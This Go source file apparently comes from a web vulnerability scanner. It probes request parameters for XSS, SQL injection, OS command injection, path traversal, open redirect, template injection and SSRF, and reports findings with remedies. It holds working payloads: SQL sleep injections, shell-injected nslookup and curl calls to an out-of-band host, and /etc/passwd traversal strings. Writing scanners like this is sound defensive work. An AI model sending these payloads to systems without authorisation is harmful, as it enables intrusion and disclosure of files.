package scan

import (
	"context"
	"fmt"
	"html"
	"math/rand/v2"
	"net/url"
	"regexp"
	"strings"
	"time"

	"github.com/rajasentinal-dot/probelight/internal/httpmsg"
	"github.com/rajasentinal-dot/probelight/internal/oast"
	"github.com/rajasentinal-dot/probelight/internal/sender"
	"github.com/rajasentinal-dot/probelight/internal/session"
)

// probe sends one request built from an insertion point.
type prober struct {
	ctx    context.Context
	client *sender.Client
	sess   *session.Session // nil when the scan is not signed in
	target sender.Target
	oast   *oast.Server
	budget *int // requests left in the whole scan
}

type sent struct {
	resp *httpmsg.Response
	body string
	ms   int64
	req  []byte
	err  error
}

func (p *prober) send(ins insertion, payload string) sent {
	if *p.budget <= 0 {
		return sent{err: context.Canceled}
	}
	*p.budget--
	req := ins.set(payload)
	var res *sender.Result
	var err error
	if p.sess != nil {
		res, req, err = p.sess.Send(p.ctx, p.target, req, &session.Probe{Kind: ins.Kind, Name: ins.Name, Payload: payload})
	} else {
		res, err = p.client.Send(p.ctx, p.target, req.Bytes(), false)
	}
	raw := req.Bytes()
	if err != nil {
		return sent{req: raw, err: err}
	}
	return sent{resp: res.Resp, body: string(res.Resp.Decoded()), ms: res.Duration.Milliseconds(), req: raw}
}

// token is a random marker unlikely to occur by chance.
func token() string {
	const cs = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, 8)
	for i := range b {
		b[i] = cs[rand.IntN(len(cs))]
	}
	return "pl" + string(b)
}

// ActiveChecks are run against each insertion point in order.
var ActiveChecks = []struct {
	Name string
	Run  func(p *prober, ins insertion, baseline sent) []Finding
}{
	{"reflected-xss", checkXSS},
	{"sql-injection", checkSQLi},
	{"os-command-injection", checkCmdi},
	{"path-traversal", checkTraversal},
	{"open-redirect", checkRedirect},
	{"ssti", checkSSTI},
	{"server-side-request-forgery", checkSSRF},
}

// ---- reflected XSS: confirmed by context, not by mere reflection ----

var htmlCtx = regexp.MustCompile(`(?s)(.{0,60})PROBE(.{0,30})`)

func checkXSS(p *prober, ins insertion, base sent) []Finding {
	mark := token()
	// Probe set: a plain marker reveals reflection and its context.
	r := p.send(ins, mark)
	if r.err != nil || !strings.Contains(r.body, mark) {
		return nil
	}
	ct := ""
	if r.resp != nil {
		ct = r.resp.ContentType()
	}
	if ct != "" && ct != "text/html" && ct != "application/xhtml+xml" {
		return nil // reflected into JSON/text: not executable as HTML
	}
	// Decide the context around the reflection and pick a breakout that, if it
	// appears verbatim, proves the metacharacters were not encoded.
	probe := strings.ReplaceAll(htmlCtx.String(), "PROBE", mark)
	loc := regexp.MustCompile(probe).FindStringSubmatch(r.body)
	before, after := "", ""
	if loc != nil {
		before, after = loc[1], loc[2]
	}
	var payload, proof string
	inTag := strings.LastIndex(before, "<") > strings.LastIndex(before, ">")
	switch {
	case attrDouble(before):
		payload, proof = mark+`"><`+mark+`>`, `"><`+mark+`>`
	case attrSingle(before):
		payload, proof = mark+`'><`+mark+`>`, `'><`+mark+`>`
	case inScript(before, after):
		payload, proof = mark+`';`+mark+`//`, `';`+mark+`//`
	case inTag:
		payload, proof = mark+` x=`+mark, ` x=`+mark
	default:
		payload, proof = `<`+mark+`>`, `<`+mark+`>`
	}
	r2 := p.send(ins, payload)
	if r2.err != nil || !strings.Contains(r2.body, proof) {
		return nil
	}
	return []Finding{{
		Type: "reflected-xss", Name: "Reflected cross-site scripting", Severity: "high", Confidence: "firm", CWE: 79,
		Param: ins.Kind + " " + ins.Name, Evidence: clip(context_(r2.body, proof), 240),
		Detail: fmt.Sprintf("The %s parameter %q is reflected into the HTML response without the encoding its context needs. The injected markup %q appeared verbatim, so script can be introduced.", ins.Kind, ins.Name, proof),
		Remedy: "Encode output for its exact context (HTML text, attribute, or script), and prefer a framework that encodes by default.",
		Req:    r2.req, Resp: respBytes(r2),
	}}
}

func attrDouble(b string) bool { return oddQuote(b, '"') }
func attrSingle(b string) bool { return oddQuote(b, '\'') }
func oddQuote(b string, q byte) bool {
	lt := strings.LastIndex(b, "<")
	if lt < 0 || strings.LastIndex(b, ">") > lt {
		return false
	}
	return strings.Count(b[lt:], string(q))%2 == 1
}
func inScript(before, after string) bool {
	o := strings.LastIndex(strings.ToLower(before), "<script")
	return o >= 0 && !strings.Contains(strings.ToLower(before[o:]), "</script")
}

// ---- SQL injection: error signature, boolean pairs, time-based fallback ----

var sqlErrors = regexp.MustCompile(`(?i)SQL syntax.{0,40}MySQL|valid MySQL result|mysql_fetch|ORA-\d{5}|PLS-\d{5}|PostgreSQL.{0,20}ERROR|pg_query\(\)|SQLite3?::|sqlite_|sqlite3\.OperationalError|SQLSTATE\[|Microsoft OLE DB|ODBC SQL Server|Unclosed quotation mark|System\.Data\.SqlClient|org\.hibernate|near "[^"]*": syntax error|unrecognized token: "`)

// sqlError finds a database error in a page, also when the page encodes it.
func sqlError(body string) string { return sqlErrors.FindString(html.UnescapeString(body)) }

var numeric = regexp.MustCompile(`^-?\d+(\.\d+)?$`)

// sqlContext is a place in a query that a value can stand in. pre leaves the
// value, and post makes the rest of the query valid again.
type sqlContext struct{ name, pre, post string }

func sqlContexts(value string) []sqlContext {
	out := []sqlContext{{"single-quoted", "' AND ", " AND 'a'='a"}, {"double-quoted", `" AND `, ` AND "a"="a`}}
	if numeric.MatchString(value) {
		out = append([]sqlContext{{"numeric", " AND ", ""}, {"numeric, in brackets", ") AND ", " AND (1=1"}}, out...)
	}
	return out
}

// sqlPair makes a true and a false condition from the same characters. Whatever
// treats the value as text, such as a search, sees the same words in both.
func sqlPair() (yes, no string) {
	a, b := 50+rand.IntN(40), 10+rand.IntN(30)
	return fmt.Sprintf("%d-%d=%d", a, b, a-b), fmt.Sprintf("%d-%d=%d", b, a, a-b)
}

func checkSQLi(p *prober, ins insertion, base sent) []Finding {
	if base.err != nil {
		return nil
	}
	// Error-based: a bare quote that provokes a database error string.
	if q := p.send(ins, ins.Value+"'"); q.err == nil {
		if m := sqlError(q.body); m != "" && sqlError(base.body) == "" {
			return []Finding{sqlFinding(ins, "an injected single quote produced a database error message", m, "firm", q)}
		}
	}
	// Boolean-based: a true condition keeps the page, a false one changes it.
	for _, c := range sqlContexts(ins.Value) {
		if f := booleanSQLi(p, ins, base, c); f != nil {
			return []Finding{*f}
		}
	}
	// Time-based: only when nothing above fired, and confirmed by repetition.
	return timingSQLi(p, ins, base)
}

// booleanSQLi compares the page for true and false conditions. One pair raises
// the suspicion. More pairs, sent in changing order, must then all agree, which
// rules out pages that vary by themselves, at random or in turn.
func booleanSQLi(p *prober, ins insertion, base sent, c sqlContext) *Finding {
	want := page(base, "", "")
	var last sent
	var ev string
	ask := func(cond string) (string, bool) {
		pl := ins.Value + c.pre + cond + c.post
		r := p.send(ins, pl)
		if r.err != nil {
			return "", false
		}
		last = r
		return page(r, pl, ins.Value), true
	}
	exact := false
	try := func(falseFirst bool) (ok bool) {
		yes, no := sqlPair()
		ev = c.pre + yes + c.post + " vs " + c.pre + no + c.post
		first, second := yes, no
		if falseFirst {
			first, second = no, yes
		}
		t, ok1 := ask(first)
		if !ok1 {
			return false
		}
		f, ok2 := ask(second)
		if !ok2 {
			return false
		}
		if falseFirst {
			t, f = f, t
		}
		if similar(want, t) > 0.97 && similar(t, f) < 0.95 && similar(want, f) < 0.95 {
			return true
		}
		// On a long page one missing row is a small change. It counts when the
		// page is otherwise the same to the byte.
		if t == want && f != want {
			exact = true
			return true
		}
		return false
	}
	if !try(false) || !try(true) || !try(false) {
		return nil
	}
	if exact { // weaker, so ask for more
		for _, falseFirst := range []bool{true, true, false, true} {
			if !try(falseFirst) {
				return nil
			}
		}
	}
	f := sqlFinding(ins, "the page changed consistently for a TRUE versus a FALSE condition ("+c.name+" value)", strings.TrimSpace(ev), "firm", last)
	return &f
}

// page is a response reduced to what the checks compare: the status and the
// body, with the payload put back to the original value where it is repeated.
func page(r sent, payload, value string) string {
	b := r.body
	if payload != "" {
		for _, enc := range []func(string) string{func(s string) string { return s }, html.EscapeString, url.QueryEscape, url.PathEscape} {
			b = strings.ReplaceAll(b, enc(payload), enc(value))
		}
	}
	status := 0
	if r.resp != nil {
		status = r.resp.Status
	}
	return fmt.Sprintf("%d\n%s", status, b)
}

// sqlDelay is the delay in seconds that the time-based check asks for.
var sqlDelay = 3

func timingSQLi(p *prober, ins insertion, base sent) []Finding {
	starts := []string{"1'"}
	if numeric.MatchString(ins.Value) {
		starts = []string{ins.Value, "1'"}
	}
	for _, v := range starts {
		for _, tpl := range []string{
			" AND (SELECT 1 FROM (SELECT SLEEP(%d))x)-- -",
			" RLIKE SLEEP(%d)-- -",
			"; SELECT pg_sleep(%d)-- -",
			" AND 3=(SELECT 3 FROM PG_SLEEP(%d))-- -",
			"; WAITFOR DELAY '0:0:%d'-- -",
		} {
			pl := func(d int) string { return v + fmt.Sprintf(tpl, d) }
			// The matching zero-delay payload must be fast, and a second slow
			// send must be slow again. This rejects a merely slow endpoint.
			if f := confirmTiming(p, ins, pl, sqlDelay); f != nil {
				out := sqlFinding(ins, fmt.Sprintf("a time-based payload delayed the response by ~%ds while its zero-delay twin returned promptly", sqlDelay), clip(pl(sqlDelay), 80), "firm", sent{})
				out.Req, out.Resp = f.Req, f.Resp
				return []Finding{out}
			}
		}
	}
	return nil
}

func sqlFinding(ins insertion, how, ev, conf string, r sent) Finding {
	return Finding{Type: "sql-injection", Name: "SQL injection", Severity: "high", Confidence: conf, CWE: 89,
		Param: ins.Kind + " " + ins.Name, Evidence: ev,
		Detail: fmt.Sprintf("The %s parameter %q is used in a SQL query without safe parameterisation: %s.", ins.Kind, ins.Name, how),
		Remedy: "Use parameterised queries or prepared statements; never build SQL by string concatenation.",
		Req:    r.req, Resp: respBytes(r)}
}

// ---- OS command injection: out-of-band, then time-based ----

func checkCmdi(p *prober, ins insertion, base sent) []Finding {
	if p.oast != nil {
		if url, tok := p.oast.NewURL("cmdi " + ins.Name); tok != "" {
			host := strings.TrimPrefix(url, "http://")
			host, _, _ = strings.Cut(host, "/")
			for _, pl := range []string{
				ins.Value + "|nslookup " + host, ins.Value + "&nslookup " + host, ins.Value + ";nslookup " + host,
				ins.Value + "`nslookup " + host + "`", ins.Value + "$(nslookup " + host + ")", ins.Value + "|curl " + url,
			} {
				if r := p.send(ins, pl); r.err == nil {
					if hit := p.oast.Wait(tok, 8*time.Second); hit != nil {
						return []Finding{{Type: "os-command-injection", Name: "OS command injection", Severity: "high", Confidence: "certain", CWE: 78,
							Param: ins.Kind + " " + ins.Name, Evidence: hit.Kind + " interaction from " + hit.From,
							Detail: fmt.Sprintf("A shell command injected through the %s parameter %q caused the target to contact Probelight's out-of-band server, proving command execution.", ins.Kind, ins.Name),
							Remedy: "Never pass user input to a shell; use argument arrays and strict allowlists.", Req: r.req, Resp: respBytes(r)}}
					}
				}
			}
		}
	}
	// Time-based fallback with confirmation.
	for _, mk := range []func(int) string{
		func(d int) string { return ins.Value + "|sleep " + itoa(d) },
		func(d int) string { return ins.Value + "&ping -c " + itoa(d+1) + " 127.0.0.1" },
		func(d int) string { return ins.Value + "`sleep " + itoa(d) + "`" },
	} {
		if f := confirmTiming(p, ins, mk, 3); f != nil {
			f.Type, f.Name, f.CWE = "os-command-injection", "OS command injection (time-based)", 78
			f.Detail = fmt.Sprintf("A command injected through the %s parameter %q delayed the response, and the delay tracked the requested sleep time.", ins.Kind, ins.Name)
			f.Remedy = "Never pass user input to a shell; use argument arrays and strict allowlists."
			return []Finding{*f}
		}
	}
	return nil
}

// confirmTiming reports a finding only when a d-second payload is slow, a
// 0-second payload is fast, and the slow result repeats.
func confirmTiming(p *prober, ins insertion, mk func(int) string, d int) *Finding {
	slow := p.send(ins, mk(d))
	if slow.err != nil || slow.ms < int64(d*1000-200) {
		return nil
	}
	fast := p.send(ins, mk(0))
	slow2 := p.send(ins, mk(d))
	if fast.err != nil || slow2.err != nil || fast.ms >= int64(d*1000)/2 || slow2.ms < int64(d*1000-200) {
		return nil
	}
	return &Finding{Severity: "high", Confidence: "firm", Param: ins.Kind + " " + ins.Name,
		Evidence: fmt.Sprintf("~%dms for sleep %d, ~%dms for sleep 0", slow2.ms, d, fast.ms), Req: slow2.req, Resp: respBytes(slow2)}
}

// ---- path traversal ----

var passwd = regexp.MustCompile(`root:.*:0:0:`)
var winIni = regexp.MustCompile(`(?i)\[(fonts|extensions|mci extensions)\]`)

func checkTraversal(p *prober, ins insertion, base sent) []Finding {
	for _, pl := range []string{
		"../../../../../../../../etc/passwd", "....//....//....//....//etc/passwd",
		"..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd",
		"..\\..\\..\\..\\..\\..\\windows\\win.ini", "..%5c..%5c..%5c..%5cwindows%5cwin.ini",
	} {
		r := p.send(ins, pl)
		if r.err != nil {
			continue
		}
		if (passwd.MatchString(r.body) && !passwd.MatchString(base.body)) || (winIni.MatchString(r.body) && !winIni.MatchString(base.body)) {
			return []Finding{{Type: "path-traversal", Name: "Path traversal", Severity: "high", Confidence: "certain", CWE: 22,
				Param: ins.Kind + " " + ins.Name, Evidence: clip(firstMatch(r.body, passwd, winIni), 120),
				Detail: fmt.Sprintf("The %s parameter %q reaches the filesystem: a traversal payload returned the contents of a system file.", ins.Kind, ins.Name),
				Remedy: "Resolve the path and confirm it stays within an allowed base directory; prefer an opaque identifier over a filename.",
				Req:    r.req, Resp: respBytes(r)}}
		}
	}
	return nil
}

// ---- open redirect ----

func checkRedirect(p *prober, ins insertion, base sent) []Finding {
	const evil = "https://probelight.example"
	for _, pl := range []string{evil, evil + "/", "//probelight.example", "/\\probelight.example", "https:/\\probelight.example"} {
		r := p.send(ins, pl)
		if r.err != nil || r.resp == nil || r.resp.Status < 300 || r.resp.Status >= 400 {
			continue
		}
		loc := r.resp.Headers.Get("Location")
		if redirectsTo(loc, "probelight.example") {
			return []Finding{{Type: "open-redirect", Name: "Open redirection", Severity: "medium", Confidence: "certain", CWE: 601,
				Param: ins.Kind + " " + ins.Name, Evidence: "Location: " + clip(loc, 160),
				Detail: fmt.Sprintf("The %s parameter %q controls the redirect target: a request was sent to an external host of the tester's choosing.", ins.Kind, ins.Name),
				Remedy: "Redirect only to a fixed allowlist of paths or hosts; do not use user input as the destination.",
				Req:    r.req, Resp: respBytes(r)}}
		}
	}
	return nil
}

func redirectsTo(loc, host string) bool {
	loc = strings.TrimSpace(loc)
	low := strings.ToLower(loc)
	if strings.HasPrefix(low, "http://"+host) || strings.HasPrefix(low, "https://"+host) || strings.HasPrefix(low, "//"+host) {
		return true
	}
	return (strings.HasPrefix(loc, "/\\") || strings.HasPrefix(loc, "\\")) && strings.Contains(low, host)
}

// ---- server-side template injection ----

func checkSSTI(p *prober, ins insertion, base sent) []Finding {
	a, b := 7919+rand.IntN(1000), 104729
	want := fmt.Sprintf("%d", a*b)
	for _, pl := range []string{
		fmt.Sprintf("${%d*%d}", a, b), fmt.Sprintf("{{%d*%d}}", a, b), fmt.Sprintf("#{%d*%d}", a, b),
		fmt.Sprintf("<%%= %d*%d %%>", a, b), fmt.Sprintf("{%d*%d}", a, b), fmt.Sprintf("*{%d*%d}", a, b),
	} {
		r := p.send(ins, pl)
		if r.err == nil && strings.Contains(r.body, want) && !strings.Contains(r.body, pl) && !strings.Contains(base.body, want) {
			return []Finding{{Type: "ssti", Name: "Server-side template injection", Severity: "high", Confidence: "firm", CWE: 1336,
				Param: ins.Kind + " " + ins.Name, Evidence: pl + " evaluated to " + want,
				Detail: fmt.Sprintf("The %s parameter %q is placed in a server-side template: an arithmetic expression was evaluated by the engine.", ins.Kind, ins.Name),
				Remedy: "Never build templates from user input; pass user data only as rendering context.",
				Req:    r.req, Resp: respBytes(r)}}
		}
	}
	return nil
}

// ---- blind SSRF to the OAST server ----

func checkSSRF(p *prober, ins insertion, base sent) []Finding {
	if p.oast == nil || !looksLikeURL(ins.Value) {
		return nil
	}
	url, tok := p.oast.NewURL("ssrf " + ins.Name)
	if tok == "" {
		return nil
	}
	r := p.send(ins, url)
	if r.err != nil {
		return nil
	}
	if hit := p.oast.Wait(tok, 8*time.Second); hit != nil {
		conf := "firm" // the target may be a legitimate fetcher; firm not certain
		return []Finding{{Type: "server-side-request-forgery", Name: "Server-side request forgery", Severity: "high", Confidence: conf, CWE: 918,
			Param: ins.Kind + " " + ins.Name, Evidence: hit.Kind + " interaction from " + hit.From,
			Detail: fmt.Sprintf("A URL supplied in the %s parameter %q was fetched by the server, which reached Probelight's out-of-band host. Confirm it can reach internal addresses.", ins.Kind, ins.Name),
			Remedy: "Fetch only allowlisted hosts; block private and link-local address ranges after DNS resolution.",
			Req:    r.req, Resp: respBytes(r)}}
	}
	return nil
}

func looksLikeURL(v string) bool {
	l := strings.ToLower(v)
	return strings.HasPrefix(l, "http://") || strings.HasPrefix(l, "https://") || strings.Contains(l, "url") || strings.Contains(l, "//")
}

func respBytes(r sent) []byte {
	if r.resp == nil {
		return nil
	}
	return r.resp.Bytes()
}
func context_(body, needle string) string {
	i := strings.Index(body, needle)
	if i < 0 {
		return needle
	}
	s, e := max(0, i-40), min(len(body), i+len(needle)+40)
	return body[s:e]
}
func firstMatch(body string, res ...*regexp.Regexp) string {
	for _, re := range res {
		if m := re.FindString(body); m != "" {
			return m
		}
	}
	return ""
}
